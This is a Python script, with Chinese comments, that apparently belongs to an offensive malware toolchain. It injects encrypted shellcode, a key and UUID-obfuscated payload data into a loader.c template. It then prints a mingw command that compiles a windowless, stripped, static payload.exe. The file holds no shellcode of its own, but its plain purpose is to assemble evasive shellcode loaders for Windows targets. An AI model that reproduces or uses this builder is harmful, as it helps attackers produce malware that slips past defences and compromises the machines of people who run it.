#!/usr/bin/env python3
"""
Merge Loader — 将加密 shellcode + 密钥 + 混淆数据注入 loader.c 模板，
生成可直接编译的 C 文件。
"""
from __future__ import annotations

import argparse
import os
import sys

TEMPLATE = os.path.join(os.path.dirname(__file__), "loader.c")


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Merge encrypted shellcode, key, and optional obfuscated data into loader.c"
    )
    parser.add_argument("encrypted_file", help="Encrypted shellcode C snippet")
    parser.add_argument("key_file", nargs="?", default=None, help="Optional decryption key C snippet")
    parser.add_argument("obfuscated_file", nargs="?", default=None, help="Optional obfuscated payload C snippet")
    parser.add_argument("-o", "--output", dest="out_file", default="loader_final.c", help="Output C file path")
    return parser.parse_args(argv)


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)

    with open(TEMPLATE, encoding="utf-8") as f:
        template = f.read()

    # 注入 shellcode
    with open(args.encrypted_file, encoding="utf-8") as f:
        sc = f.read()
    template = template.replace("// SHELLCODE_PLACEHOLDER", sc)

    # 注入密钥
    if args.key_file:
        with open(args.key_file, encoding="utf-8") as f:
            key = f.read()
        template = template.replace("// KEY_PLACEHOLDER", key)

    # 注入混淆数据
    if args.obfuscated_file:
        with open(args.obfuscated_file, encoding="utf-8") as f:
            obf = f.read()
        template = template.replace("// UUID_PLACEHOLDER", obf)

    with open(args.out_file, "w", encoding="utf-8", newline="\n") as f:
        f.write(template)
    print(f"[+] {args.out_file}")
    print(f"    编译: x86_64-w64-mingw32-gcc -o payload.exe {args.out_file} -mwindows -Os -static -s -lrpcrt4")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
